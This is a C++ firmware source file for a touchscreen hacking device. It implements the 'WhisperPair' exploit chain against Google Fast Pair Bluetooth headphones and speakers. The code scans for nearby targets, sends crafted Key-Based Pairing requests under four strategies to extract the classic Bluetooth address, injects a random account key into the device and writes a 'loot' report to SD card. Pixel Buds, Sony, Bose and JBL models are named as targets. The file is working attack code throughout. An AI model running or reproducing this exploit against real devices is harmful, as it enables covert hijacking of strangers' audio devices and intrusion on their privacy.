// AWOKxDAG — WhisperPair (CVE-2025-36911) Fast Pair KBP exploit flow
// (compiled as part of the sketch; see awok_common.h)
//
// Hybrid port of HaleHound-CYD v3.5.5 `bluetooth_attacks.cpp` WhisperPair
// namespace (MIT, Jesse C. Hale) reimplemented on NimBLE for the Dual C5:
//   1. scan for Google Fast Pair advertisers (service data UUID 0xFE2C)
//   2. probe the selected device's Fast Pair service (0xFE2C) for the
//      Key-Based Pairing characteristic (fe2c1234-...)
//   3. attack: four KBP request strategies, account-key injection, passkey /
//      additional-data / model-ID / firmware-revision enumeration
//   4. report + optional loot file in /awokxdag/whisperpair_<mac>.txt
//
// BLE Central is required, so this is limited to the C5 screen boards that
// build the gatt-audit NimBLE profile (Central + Observer + Broadcaster).

#if defined(AWOK_GATT_AUDIT) && !defined(AWOK_HEADLESS)
#define AWOK_WHISPERPAIR_SUPPORTED 1
#else
#define AWOK_WHISPERPAIR_SUPPORTED 0
#endif

constexpr int kWpMaxDevices = 16;
constexpr uint32_t kWpScanMs = 6000;
constexpr int kWpReportPages = 2;

enum WpResult : uint8_t {
  kWpNone = 0,
  kWpUnreachable,
  kWpNoService,
  kWpNoChar,
  kWpExposed,
  kWpVulnerable
};

enum WpPhase : uint8_t { kWpList, kWpProbeResult, kWpAttack, kWpReport };

struct WpModel {
  uint8_t id[3];
  const char* name;
};

static const WpModel kWpModels[] = {
    {{0xD9, 0x93, 0x30}, "Pixel Buds Pro"}, {{0x82, 0x1F, 0x66}, "Pixel Buds A"},
    {{0x71, 0x7F, 0x41}, "Pixel Buds"},     {{0xF5, 0x24, 0x94}, "Sony WH-XM4"},
    {{0xF0, 0x09, 0x17}, "Sony WH-XM5"},    {{0x01, 0x00, 0x06}, "Bose NC 700"},
    {{0xEF, 0x44, 0x63}, "Bose QC Ultra"},  {{0x03, 0x1E, 0x06}, "JBL Flip 6"},
    {{0x92, 0xB2, 0x5E}, "JBL LivePro2"},   {{0x1E, 0x89, 0xA7}, "Razer HH"},
    {{0x02, 0xAA, 0x91}, "Jabra 75t"},      {{0x2D, 0x7A, 0x23}, "Nothing Ear1"},
    {{0xD4, 0x46, 0xA7}, "Sony LinkBuds"},  {{0x72, 0xEF, 0x62}, "Gal Buds FE"},
    {{0xF5, 0x8D, 0x14}, "JBL Buds Pro"}};
constexpr int kWpModelCount =
    static_cast<int>(sizeof(kWpModels) / sizeof(kWpModels[0]));

struct WpDevice {
  char addr[18] = {0};
  uint8_t addrType = 0;
  int8_t rssi = -127;
  uint32_t modelId = 0;
  char name[24] = {0};
  uint8_t result = kWpNone;
};

struct WpStrategy {
  const char* name;
  uint8_t flags;
};

static const WpStrategy kWpStrategies[] = {
    {"RAW_KBP", 0x11}, {"WITH_SEEKER", 0x02}, {"RETROACTIVE", 0x0A},
    {"EXTENDED", 0x10}};
constexpr int kWpStrategyCount =
    static_cast<int>(sizeof(kWpStrategies) / sizeof(kWpStrategies[0]));

struct WpAttackResult {
  bool phase1Done = false;
  bool phase2Done = false;
  bool phase3Done = false;
  int strategyUsed = -1;
  uint8_t brEdrAddr[6] = {0};
  bool hasBrEdr = false;
  uint8_t kbpResp[20] = {0};
  size_t kbpRespLen = 0;
  bool acctKeyWritten = false;
  uint8_t acctKey[16] = {0};
  bool hasPasskey = false;
  bool hasAdditional = false;
  bool hasModelId = false;
  uint8_t modelIdBytes[3] = {0};
  bool hasFirmware = false;
  char firmware[20] = {0};
  uint8_t strategyResults[4] = {0};  // 0 = not tried, 1 = fail, 2 = success
};

#if AWOK_WHISPERPAIR_SUPPORTED

static WpDevice wpDevices[kWpMaxDevices];
static int wpDeviceCount = 0;
static int wpSelected = -1;
static WpPhase wpPhase = kWpList;
static int wpReportPage = 0;
static bool wpSdOk = false;
static char wpProbeMessage[48] = {0};
static char wpStatus[48] = {0};
static WpAttackResult wpResult;

static NimBLEClient* wpClient = nullptr;
static volatile bool wpNotifRx = false;
static uint8_t wpNotifData[64];
static volatile size_t wpNotifLen = 0;

static uint8_t wpHexVal(char c) {
  if (c >= '0' && c <= '9') return static_cast<uint8_t>(c - '0');
  if (c >= 'a' && c <= 'f') return static_cast<uint8_t>(c - 'a' + 10);
  if (c >= 'A' && c <= 'F') return static_cast<uint8_t>(c - 'A' + 10);
  return 0;
}

static void wpParseAddr(const char* text, uint8_t out[6]) {
  for (int i = 0; i < 6; ++i) {
    const char* pair = text + i * 3;
    out[i] = static_cast<uint8_t>((wpHexVal(pair[0]) << 4) | wpHexVal(pair[1]));
  }
}

static void wpNotifyCb(NimBLERemoteCharacteristic*, uint8_t* data, size_t len,
                       bool) {
  wpNotifLen = len > sizeof(wpNotifData) ? sizeof(wpNotifData) : len;
  memcpy(wpNotifData, data, wpNotifLen);
  wpNotifRx = true;
}

static const char* wpLookupModel(uint32_t mid) {
  for (int i = 0; i < kWpModelCount; ++i) {
    const uint32_t m = (static_cast<uint32_t>(kWpModels[i].id[0]) << 16) |
                       (static_cast<uint32_t>(kWpModels[i].id[1]) << 8) |
                       kWpModels[i].id[2];
    if (m == mid) return kWpModels[i].name;
  }
  return nullptr;
}

static const char* wpResultStr(uint8_t r) {
  switch (r) {
    case kWpUnreachable: return "UNREACHABLE";
    case kWpNoService: return "NO FP SERVICE";
    case kWpNoChar: return "SECURE";
    case kWpExposed: return "EXPOSED";
    case kWpVulnerable: return "VULNERABLE";
    default: return "NOT TESTED";
  }
}

static uint16_t wpResultColor(uint8_t r) {
  switch (r) {
    case kWpNoChar: return kGood;
    case kWpExposed: return kWarn;
    case kWpVulnerable: return kBad;
    default: return kMuted;
  }
}

static void wpReleaseClient() {
  if (!wpClient) return;
  if (wpClient->isConnected()) {
    wpClient->disconnect();
    const uint32_t started = millis();
    while (wpClient->isConnected() && millis() - started < 1500) delay(10);
    delay(20);
  }
  if (!wpClient->isConnected()) {
    if (NimBLEDevice::deleteClient(wpClient)) wpClient = nullptr;
  }
}

static bool wpConnectSelected() {
  if (wpSelected < 0 || wpSelected >= wpDeviceCount) return false;
  if (wpClient && wpClient->isConnected()) return true;
  wpReleaseClient();
  if (!wpClient) wpClient = NimBLEDevice::createClient();
  if (!wpClient) return false;
  wpClient->setConnectTimeout(5000);
  const WpDevice& d = wpDevices[wpSelected];
  const NimBLEAddress address(d.addr, d.addrType);
  return wpClient->connect(address, true, false, false);
}

static NimBLERemoteService* wpFindFastPairService() {
  if (!wpClient) return nullptr;
  NimBLERemoteService* svc =
      wpClient->getService(NimBLEUUID("0000fe2c-0000-1000-8000-00805f9b34fb"));
  if (!svc) svc = wpClient->getService(NimBLEUUID(static_cast<uint16_t>(0xFE2C)));
  return svc;
}

static NimBLERemoteCharacteristic* wpFindKbp(char* outUuid = nullptr) {
  NimBLERemoteService* svc = wpFindFastPairService();
  if (!svc) return nullptr;
  const char* kbpUuid = "fe2c1234-8366-4814-8eb0-01de32100bea";
  NimBLERemoteCharacteristic* chr = svc->getCharacteristic(kbpUuid);
  if (outUuid) strcpy(outUuid, kbpUuid);
  return chr;
}

static void wpScanDevices() {
  wpDeviceCount = 0;
  wpSelected = -1;
  wpReportPage = 0;
  wpSdOk = false;
  wpPhase = kWpList;
  wpProbeMessage[0] = 0;
  reconResultPage = 0;
  wpReleaseClient();
  if (!ensureBleReady(false)) {
    whisperPairActive = false;
    return;
  }
  drawWhisperPair();
  NimBLEScan* scan = NimBLEDevice::getScan();
  configureBleScan(scan, nullptr, true, 100, 80, 0);
  NimBLEScanResults results = scan->getResults(kWpScanMs, false);
  const int total = results.getCount();
  for (int i = 0; i < total && wpDeviceCount < kWpMaxDevices; ++i) {
    const NimBLEAdvertisedDevice* device = results.getDevice(i);
    if (!device) continue;
    bool found = false;
    std::string sd;
    for (int s = 0; s < device->getServiceDataCount(); ++s) {
      if (device->getServiceDataUUID(s) ==
          NimBLEUUID(static_cast<uint16_t>(0xFE2C))) {
        sd = device->getServiceData(s);
        found = true;
        break;
      }
    }
    if (!found || sd.length() < 3) continue;
    const std::string addrStr = device->getAddress().toString();
    bool dup = false;
    for (int j = 0; j < wpDeviceCount; ++j) {
      if (strcmp(wpDevices[j].addr, addrStr.c_str()) == 0) {
        dup = true;
        break;
      }
    }
    if (dup) continue;

    WpDevice& d = wpDevices[wpDeviceCount];
    strncpy(d.addr, addrStr.c_str(), sizeof(d.addr) - 1);
    d.addr[sizeof(d.addr) - 1] = 0;
    d.addrType = device->getAddressType();
    d.rssi = device->getRSSI();
    d.result = kWpNone;
    d.modelId = (static_cast<uint32_t>(static_cast<uint8_t>(sd[0])) << 16) |
                (static_cast<uint32_t>(static_cast<uint8_t>(sd[1])) << 8) |
                static_cast<uint8_t>(sd[2]);
    const char* known = wpLookupModel(d.modelId);
    if (known) {
      strncpy(d.name, known, sizeof(d.name) - 1);
    } else if (device->haveName()) {
      strncpy(d.name, device->getName().c_str(), sizeof(d.name) - 1);
    } else {
      snprintf(d.name, sizeof(d.name), "FP:%06X", static_cast<unsigned>(d.modelId));
    }
    d.name[sizeof(d.name) - 1] = 0;
    Serial.printf("[whisperpair] %s %s rssi=%d model=0x%06X\n", d.name, d.addr,
                  static_cast<int>(d.rssi), static_cast<unsigned>(d.modelId));
    wpDeviceCount++;
  }
  scan->clearResults();
  Serial.printf("$WHISPERPAIR,SCAN,%d\n", wpDeviceCount);
  wpPhase = kWpList;
  drawWhisperPair();
}

static void wpProbeDevice(int index) {
  if (index < 0 || index >= wpDeviceCount) return;
  wpReleaseClient();
  wpSelected = index;
  wpPhase = kWpProbeResult;
  wpSdOk = false;
  wpNotifRx = false;
  wpNotifLen = 0;
  WpDevice& d = wpDevices[index];
  d.result = kWpUnreachable;
  snprintf(wpProbeMessage, sizeof(wpProbeMessage), "Connecting...");
  drawWhisperPair();

  if (!wpConnectSelected()) {
    snprintf(wpProbeMessage, sizeof(wpProbeMessage), "GATT connect failed");
    Serial.printf("$WHISPERPAIR,PROBE,%s,%s,UNREACHABLE\n", d.addr, d.name);
    drawWhisperPair();
    return;
  }
  snprintf(wpProbeMessage, sizeof(wpProbeMessage), "Finding FP service...");
  drawWhisperPair();
  NimBLERemoteService* svc = wpFindFastPairService();
  if (!svc) {
    d.result = kWpNoService;
    wpReleaseClient();
    snprintf(wpProbeMessage, sizeof(wpProbeMessage), "Fast Pair service absent");
    Serial.printf("$WHISPERPAIR,PROBE,%s,%s,NO_SERVICE\n", d.addr, d.name);
    drawWhisperPair();
    return;
  }
  snprintf(wpProbeMessage, sizeof(wpProbeMessage), "Finding KBP char...");
  drawWhisperPair();
  NimBLERemoteCharacteristic* kbp = wpFindKbp();
  if (!kbp) {
    d.result = kWpNoChar;
    wpReleaseClient();
    snprintf(wpProbeMessage, sizeof(wpProbeMessage), "KBP char absent (patched)");
    Serial.printf("$WHISPERPAIR,PROBE,%s,%s,SECURE\n", d.addr, d.name);
    drawWhisperPair();
    return;
  }
  d.result = kWpExposed;
  if (kbp->canNotify()) {
    kbp->subscribe(true, wpNotifyCb);
    delay(100);
  }
  snprintf(wpProbeMessage, sizeof(wpProbeMessage), "Sending KBP request...");
  drawWhisperPair();
  uint8_t req[16] = {0};
  req[0] = 0x00;  // KBP request message type
  req[1] = 0x40;  // request provider BR/EDR address
  uint8_t addrBytes[6] = {0};
  wpParseAddr(d.addr, addrBytes);
  memcpy(&req[4], addrBytes, 6);
  for (int i = 10; i < 16; ++i) req[i] = static_cast<uint8_t>(esp_random() & 0xFF);
  kbp->writeValue(req, 16, kbp->canWrite());
  const uint32_t t0 = millis();
  while (millis() - t0 < 3000 && !wpNotifRx) delay(20);
  if (wpNotifRx) d.result = kWpVulnerable;
  snprintf(wpProbeMessage, sizeof(wpProbeMessage), "%s", wpResultStr(d.result));
  Serial.printf("$WHISPERPAIR,PROBE,%s,%s,%s\n", d.addr, d.name,
                wpResultStr(d.result));
  drawWhisperPair();
}

static void wpRunAttack() {
  if (wpSelected < 0 || wpSelected >= wpDeviceCount) return;
  WpDevice& d = wpDevices[wpSelected];
  wpPhase = kWpAttack;
  memset(&wpResult, 0, sizeof(wpResult));
  wpResult.strategyUsed = -1;
  snprintf(wpStatus, sizeof(wpStatus), "Reconnecting...");
  drawWhisperPair();

  if (!wpConnectSelected()) {
    wpPhase = kWpProbeResult;
    snprintf(wpProbeMessage, sizeof(wpProbeMessage), "Reconnect failed");
    drawWhisperPair();
    return;
  }
  NimBLERemoteService* svc = wpFindFastPairService();
  NimBLERemoteCharacteristic* kbp = svc ? wpFindKbp() : nullptr;
  if (!svc || !kbp) {
    wpReleaseClient();
    wpPhase = kWpProbeResult;
    d.result = !svc ? kWpNoService : kWpNoChar;
    snprintf(wpProbeMessage, sizeof(wpProbeMessage), "FP service/KBP missing");
    drawWhisperPair();
    return;
  }
  if (kbp->canNotify()) kbp->subscribe(true, wpNotifyCb);
  delay(100);

  uint8_t addrBytes[6] = {0};
  wpParseAddr(d.addr, addrBytes);

  // Phase 1: multi-strategy KBP request loop.
  for (int s = 0; s < kWpStrategyCount; ++s) {
    snprintf(wpStatus, sizeof(wpStatus), "Strategy %d: %s", s + 1,
             kWpStrategies[s].name);
    drawWhisperPair();
    uint8_t req[16] = {0};
    req[0] = 0x00;
    req[1] = kWpStrategies[s].flags;
    memcpy(&req[4], addrBytes, 6);
    for (int i = 10; i < 16; ++i)
      req[i] = static_cast<uint8_t>(esp_random() & 0xFF);
    wpNotifRx = false;
    wpNotifLen = 0;
    kbp->writeValue(req, 16, kbp->canWrite());
    const uint32_t t0 = millis();
    while (millis() - t0 < 2000 && !wpNotifRx) delay(20);
    if (wpNotifRx) {
      wpResult.strategyResults[s] = 2;
      if (wpResult.strategyUsed < 0) {
        wpResult.strategyUsed = s;
        wpResult.kbpRespLen = wpNotifLen;
        memcpy(wpResult.kbpResp, wpNotifData, wpNotifLen);
        if (wpNotifLen >= 7) {
          memcpy(wpResult.brEdrAddr, &wpNotifData[1], 6);
          wpResult.hasBrEdr = true;
        }
      }
      Serial.printf("[whisperpair] strategy %s response (%u B)\n",
                    kWpStrategies[s].name,
                    static_cast<unsigned>(wpNotifLen));
    } else {
      wpResult.strategyResults[s] = 1;
    }
    delay(200);
  }
  wpResult.phase1Done = true;

  // Phase 2: account key injection.
  snprintf(wpStatus, sizeof(wpStatus), "Phase 2: account key...");
  drawWhisperPair();
  NimBLERemoteCharacteristic* acct =
      svc->getCharacteristic("fe2c1236-8366-4814-8eb0-01de32100bea");
  if (acct) {
    for (int i = 0; i < 16; ++i)
      wpResult.acctKey[i] = static_cast<uint8_t>(esp_random() & 0xFF);
    wpResult.acctKeyWritten =
        acct->writeValue(wpResult.acctKey, 16, acct->canWrite());
  }
  wpResult.phase2Done = true;

  // Phase 3: characteristic enumeration + firmware revision.
  snprintf(wpStatus, sizeof(wpStatus), "Phase 3: intel...");
  drawWhisperPair();
  NimBLERemoteCharacteristic* pk =
      svc->getCharacteristic("fe2c1235-8366-4814-8eb0-01de32100bea");
  wpResult.hasPasskey = pk != nullptr;
  NimBLERemoteCharacteristic* ad =
      svc->getCharacteristic("fe2c1237-8366-4814-8eb0-01de32100bea");
  wpResult.hasAdditional = ad != nullptr;
  NimBLERemoteCharacteristic* mid =
      svc->getCharacteristic("fe2c1233-8366-4814-8eb0-01de32100bea");
  if (mid && mid->canRead()) {
    NimBLEAttValue mv = mid->readValue();
    if (mv.size() >= 3) {
      memcpy(wpResult.modelIdBytes, mv.data(), 3);
      wpResult.hasModelId = true;
    }
  }
  NimBLERemoteService* dis =
      wpClient->getService(NimBLEUUID(static_cast<uint16_t>(0x180A)));
  if (dis) {
    NimBLERemoteCharacteristic* fw =
        dis->getCharacteristic(NimBLEUUID(static_cast<uint16_t>(0x2A26)));
    if (fw && fw->canRead()) {
      NimBLEAttValue fv = fw->readValue();
      size_t n = fv.size();
      if (n > sizeof(wpResult.firmware) - 1) n = sizeof(wpResult.firmware) - 1;
      if (n > 0) {
        memcpy(wpResult.firmware, fv.data(), n);
        wpResult.firmware[n] = 0;
        wpResult.hasFirmware = true;
      }
    }
  }
  wpResult.phase3Done = true;
  wpReleaseClient();

  wpPhase = kWpReport;
  wpReportPage = 0;
  Serial.printf(
      "$WHISPERPAIR,RESULT,%s,%s,%s,%d,%s,%d,%02X%02X%02X,%s\n", d.addr,
      d.name, wpResultStr(d.result), wpResult.strategyUsed,
      wpResult.hasBrEdr ? "br_edr" : "no_br_edr", wpResult.acctKeyWritten,
      wpResult.hasModelId ? wpResult.modelIdBytes[0] : 0,
      wpResult.hasModelId ? wpResult.modelIdBytes[1] : 0,
      wpResult.hasModelId ? wpResult.modelIdBytes[2] : 0,
      wpResult.hasFirmware ? wpResult.firmware : "-");
  recordFirmwareAudit("active_test", "whisperpair_attack",
                      wpResult.strategyUsed >= 0 ? "success" : "no_response",
                      "address=" + String(d.addr) +
                          "; strategy=" + String(wpResult.strategyUsed) +
                          "; acct_key=" +
                          (wpResult.acctKeyWritten ? "written" : "failed"));
  drawWhisperPair();
}

static bool wpSaveLoot() {
  if (wpSelected < 0 || wpSelected >= wpDeviceCount) return false;
  if (!ensureSdCard()) return false;
  const WpDevice& d = wpDevices[wpSelected];
  char safe[18];
  snprintf(safe, sizeof(safe), "%s", d.addr);
  for (int i = 0; i < 17; ++i)
    if (safe[i] == ':') safe[i] = '-';
  char path[64];
  snprintf(path, sizeof(path), "/awokxdag/whisperpair_%s.txt", safe);
  File file = SD.open(path, FILE_WRITE);
  if (!file) {
    sdReady = false;
    return false;
  }
  file.println("========================================");
  file.println("  WHISPERPAIR INTEL REPORT");
  file.println("  CVE-2025-36911 Fast Pair KBP chain");
  file.println("  Logic ported from HaleHound-CYD v3.5.5 (MIT)");
  file.println("========================================");
  file.println();
  file.printf("Target: %s\n", d.name);
  file.printf("BLE MAC: %s\n", d.addr);
  file.printf("RSSI:   %d dBm\n", static_cast<int>(d.rssi));
  file.printf("Model:  0x%06X\n", static_cast<unsigned>(d.modelId));
  file.printf("Probe:  %s\n", wpResultStr(d.result));
  file.printf("Strategy used: %d (%s)\n", wpResult.strategyUsed,
              wpResult.strategyUsed >= 0
                  ? kWpStrategies[wpResult.strategyUsed].name
                  : "none");
  if (wpResult.hasBrEdr) {
    file.printf("BR/EDR: %02X:%02X:%02X:%02X:%02X:%02X\n",
                wpResult.brEdrAddr[0], wpResult.brEdrAddr[1],
                wpResult.brEdrAddr[2], wpResult.brEdrAddr[3],
                wpResult.brEdrAddr[4], wpResult.brEdrAddr[5]);
  } else {
    file.println("BR/EDR: not extracted");
  }
  if (wpResult.acctKeyWritten) {
    file.print("Account key written: ");
    for (int i = 0; i < 16; ++i) file.printf("%02X", wpResult.acctKey[i]);
    file.println();
  } else {
    file.println("Account key: not written");
  }
  if (wpResult.hasModelId) {
    file.printf("Model ID char: %02X%02X%02X\n", wpResult.modelIdBytes[0],
                wpResult.modelIdBytes[1], wpResult.modelIdBytes[2]);
  }
  file.printf("Firmware: %s\n",
              wpResult.hasFirmware ? wpResult.firmware : "unknown");
  file.printf("Passkey char: %s\n", wpResult.hasPasskey ? "found" : "absent");
  file.printf("Additional data char: %s\n",
              wpResult.hasAdditional ? "found" : "absent");
  file.println();
  file.print("Strategy results:");
  for (int s = 0; s < kWpStrategyCount; ++s) {
    file.printf(" %s=%u", kWpStrategies[s].name, wpResult.strategyResults[s]);
  }
  file.println();
  if (wpResult.kbpRespLen) {
    file.print("KBP response:");
    for (size_t i = 0; i < wpResult.kbpRespLen; ++i)
      file.printf(" %02X", wpResult.kbpResp[i]);
    file.println();
  }
  file.println("========================================");
  file.close();
  Serial.printf("[whisperpair] loot saved to %s\n", path);
  return true;
}

static void wpDrawLine(int y, uint16_t color, const String& text) {
  display.setTextSize(1);
  display.setTextColor(color, kBackground);
  display.setCursor(scaleX(6), scaleY(y));
  display.print(clipped(text, 38));
}
#endif  // AWOK_WHISPERPAIR_SUPPORTED

void drawWhisperPair() {
  currentView = View::kWhisperPair;
  display.fillScreen(kBackground);
#if !AWOK_WHISPERPAIR_SUPPORTED
  drawHeader("WHISPERPAIR", "not available on this build");
  display.setTextSize(1);
  display.setTextColor(kWarn, kBackground);
  display.setCursor(scaleX(8), scaleY(64));
  display.print("WhisperPair needs BLE Central.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(8), scaleY(84));
  display.print("Only the C5 screen (gatt-audit)");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("profile builds the GATT client.");
  drawConfirmBanner();
  drawFooter("Back", "Home");
  return;
#else
  if (wpPhase == kWpList) {
    drawHeader("WHISPERPAIR",
               String(wpDeviceCount) + " Fast Pair dev(s)" +
                   reconResultPageLabel(wpDeviceCount));
    const int startIdx = reconResultPage * kMenuPerPage;
    for (int row = 0; row < kMenuPerPage; ++row) {
      const int idx = startIdx + row;
      if (idx >= wpDeviceCount) break;
      char det[48];
      snprintf(det, sizeof(det), "%s  %d dBm  %s", wpDevices[idx].addr,
               static_cast<int>(wpDevices[idx].rssi),
               wpResultStr(wpDevices[idx].result));
      const uint16_t outline = idx == wpSelected
                                   ? kGood
                                   : wpResultColor(wpDevices[idx].result);
      drawMenuCard(kMenuFirstY + row * kMenuRowPitch, wpDevices[idx].name, det,
                   outline);
    }
    if (wpDeviceCount == 0) {
      display.setTextColor(kMuted, kBackground);
      display.setCursor(scaleX(10), scaleY(74));
      display.print("No 0xFE2C advertisers found yet.");
      display.setCursor(scaleX(10), scaleY(90));
      display.print("Tap Rescan to scan 6 s again.");
    }
    drawReconResultFooter("Back", "Rescan", wpDeviceCount);
    drawConfirmBanner();
  } else if (wpPhase == kWpProbeResult) {
    const WpDevice& d = wpDevices[wpSelected];
    drawHeader("WHISPERPAIR", String(d.name) + " | " + wpResultStr(d.result));
    display.setTextSize(2);
    display.setTextColor(wpResultColor(d.result), kBackground);
    display.setCursor(scaleX(8), scaleY(54));
    display.print(wpResultStr(d.result));
    wpDrawLine(94, kForeground, String("Target: ") + d.name);
    wpDrawLine(108, kForeground, String("BLE: ") + d.addr);
    wpDrawLine(122, kMuted, String("RSSI: ") + String(d.rssi) + " dBm");
    wpDrawLine(136, kMuted, String("Model: 0x") + String(d.modelId, HEX));
    wpDrawLine(154, kWarn, String(wpProbeMessage));
    const bool canAttack = d.result == kWpExposed || d.result == kWpVulnerable;
    display.setTextColor(kMuted, kBackground);
    display.setCursor(scaleX(8), scaleY(184));
    display.print(canAttack ? "Tap Attack to run the KBP chain."
                            : "Attack unavailable for this probe result.");
    drawConfirmBanner();
    drawFooter("List", canAttack ? "Attack" : "Home");
  } else if (wpPhase == kWpAttack) {
    drawHeader("WHISPERPAIR", "attacking...");
    display.setTextSize(2);
    display.setTextColor(kBad, kBackground);
    display.setCursor(scaleX(8), scaleY(56));
    display.print("ATTACKING");
    wpDrawLine(98, kForeground, String("Target: ") + wpDevices[wpSelected].name);
    wpDrawLine(112, kForeground, wpDevices[wpSelected].addr);
    wpDrawLine(136, kWarn, String(wpStatus));
    wpDrawLine(160, kMuted, "Do not power off during attack.");
    drawFooter("Wait", "Wait");
  } else {  // kWpReport
    const WpDevice& d = wpDevices[wpSelected];
    drawHeader("WHISPERPAIR REPORT",
               "page " + String(wpReportPage + 1) + "/" + String(kWpReportPages));
    if (wpReportPage == 0) {
      wpDrawLine(52, kForeground, String("Target: ") + d.name);
      wpDrawLine(66, kForeground, String("BLE: ") + d.addr);
      wpDrawLine(80, wpResultColor(d.result),
                 String("Result: ") + wpResultStr(d.result));
      wpDrawLine(94, kAccent,
                 String("Strategy: ") +
                     (wpResult.strategyUsed >= 0
                          ? String(kWpStrategies[wpResult.strategyUsed].name)
                          : String("none")));
      if (wpResult.hasBrEdr) {
        char br[40];
        snprintf(br, sizeof(br), "%02X:%02X:%02X:%02X:%02X:%02X",
                 wpResult.brEdrAddr[0], wpResult.brEdrAddr[1],
                 wpResult.brEdrAddr[2], wpResult.brEdrAddr[3],
                 wpResult.brEdrAddr[4], wpResult.brEdrAddr[5]);
        wpDrawLine(108, kBad, String("BR/EDR: ") + br);
      } else {
        wpDrawLine(108, kMuted, "BR/EDR: not extracted");
      }
      wpDrawLine(122, wpResult.acctKeyWritten ? kGood : kMuted,
                 wpResult.acctKeyWritten ? "Account key WRITTEN"
                                         : "Account key not written");
      if (wpResult.hasModelId) {
        char mid[32];
        snprintf(mid, sizeof(mid), "%02X%02X%02X", wpResult.modelIdBytes[0],
                 wpResult.modelIdBytes[1], wpResult.modelIdBytes[2]);
        wpDrawLine(136, kForeground, String("Model ID: ") + mid);
      } else {
        wpDrawLine(136, kMuted, "Model ID: not readable");
      }
      wpDrawLine(150, wpResult.hasFirmware ? kForeground : kMuted,
                 String("Firmware: ") +
                     (wpResult.hasFirmware ? wpResult.firmware : "unknown"));
      wpDrawLine(164, kMuted,
                 String("Passkey: ") +
                     (wpResult.hasPasskey ? "found" : "absent") +
                     " Additional: " +
                     (wpResult.hasAdditional ? "found" : "absent"));
    } else {
      wpDrawLine(52, kAccent, "KBP strategy results:");
      for (int s = 0; s < kWpStrategyCount; ++s) {
        const char* state = wpResult.strategyResults[s] == 2
                                ? "RESPONSE"
                                : (wpResult.strategyResults[s] == 1 ? "no response"
                                                                    : "not tried");
        wpDrawLine(68 + s * 14, wpResult.strategyResults[s] == 2 ? kGood : kMuted,
                   String("  ") + kWpStrategies[s].name + ": " + state);
      }
      wpDrawLine(132, kAccent, "Raw KBP notification:");
      if (wpResult.kbpRespLen) {
        char hex[64] = {0};
        size_t pos = 0;
        for (size_t i = 0; i < wpResult.kbpRespLen && pos + 3 < sizeof(hex); ++i) {
          pos += snprintf(hex + pos, sizeof(hex) - pos, "%02X",
                          wpResult.kbpResp[i]);
        }
        wpDrawLine(146, kForeground, String(hex).substring(0, 38));
        if (wpResult.kbpRespLen * 2 > 38)
          wpDrawLine(160, kForeground, String(hex).substring(38, 76));
      } else {
        wpDrawLine(146, kMuted, "(none)");
      }
      wpDrawLine(182, kMuted, "Save writes /awokxdag/whisperpair_*.txt");
    }
    drawFourButtonFooter("Attacks", "Prev", "Next", wpSdOk ? "Saved" : "Save");
  }
#endif
}

void startWhisperPair() {
  if (!confirmActiveTest("WhisperPair")) {
    whisperPairActive = false;
#if AWOK_WHISPERPAIR_SUPPORTED
    wpPhase = kWpList;
#endif
    drawWhisperPair();
    return;
  }
#if !AWOK_WHISPERPAIR_SUPPORTED
  whisperPairActive = false;
  drawWhisperPair();
  return;
#else
  if (!stopActiveTools()) return;
  whisperPairActive = true;
  signalMonitorActive = false;
  wpReleaseClient();
  wpPhase = kWpList;
  wpDeviceCount = 0;
  wpSelected = -1;
  wpReportPage = 0;
  wpSdOk = false;
  recordFirmwareAudit("active_test", "whisperpair_scan", "success",
                      "Fast Pair scan started");
  Serial.println("[whisperpair] scan started");
  wpScanDevices();
  if (whisperPairActive) drawWhisperPair();
#endif
}

void stopWhisperPair() {
  if (!whisperPairActive) return;
  whisperPairActive = false;
#if AWOK_WHISPERPAIR_SUPPORTED
  wpReleaseClient();
  if (wpClient == nullptr) releaseBleMemory();
  recordFirmwareAudit("active_test", "whisperpair_scan", "stopped",
                      "devices=" + String(wpDeviceCount));
#endif
  Serial.println("[whisperpair] stopped");
}

void updateWhisperPair() {
  // Probe and attack runs are blocking; no background work is needed here.
}

void handleWhisperPairTouch(int x, int y) {
#if !AWOK_WHISPERPAIR_SUPPORTED
  if (x < kDesignWidth / 2) drawAttacksMenu();
  else drawHome();
  return;
#else
  if (wpPhase == kWpList) {
    if (y >= kMenuFirstY && y < kFooterTopDesign) {
      const int row = (y - kMenuFirstY) / kMenuRowPitch;
      const int within = (y - kMenuFirstY) - row * kMenuRowPitch;
      const int idx = reconResultPage * kMenuPerPage + row;
      if (row < kMenuPerPage && within < kMenuCardHeight && idx < wpDeviceCount)
        wpProbeDevice(idx);
      return;
    }
    if (y < kFooterTopDesign) return;
    const int a = reconResultFooterHit(x, wpDeviceCount, true);
    if (a == 0) {
      stopWhisperPair();
      drawAttacksMenu();
    } else if (a == 3) {
      wpScanDevices();
    } else {
      drawWhisperPair();
    }
    return;
  }
  if (wpPhase == kWpProbeResult) {
    if (y < kFooterTopDesign) return;
    if (x < kDesignWidth / 2) {
      wpPhase = kWpList;
      drawWhisperPair();
    } else {
      const WpDevice& d = wpDevices[wpSelected];
      if (d.result == kWpExposed || d.result == kWpVulnerable) {
        wpRunAttack();
      } else {
        stopWhisperPair();
        drawAttacksMenu();
      }
    }
    return;
  }
  if (wpPhase == kWpAttack) return;
  // Report
  if (y < kFooterTopDesign) return;
  if (x < 60) {
    stopWhisperPair();
    drawAttacksMenu();
  } else if (x < 120) {
    wpReportPage = (wpReportPage + kWpReportPages - 1) % kWpReportPages;
    drawWhisperPair();
  } else if (x < 180) {
    wpReportPage = (wpReportPage + 1) % kWpReportPages;
    drawWhisperPair();
  } else {
    wpSdOk = wpSaveLoot();
    drawWhisperPair();
  }
#endif
}
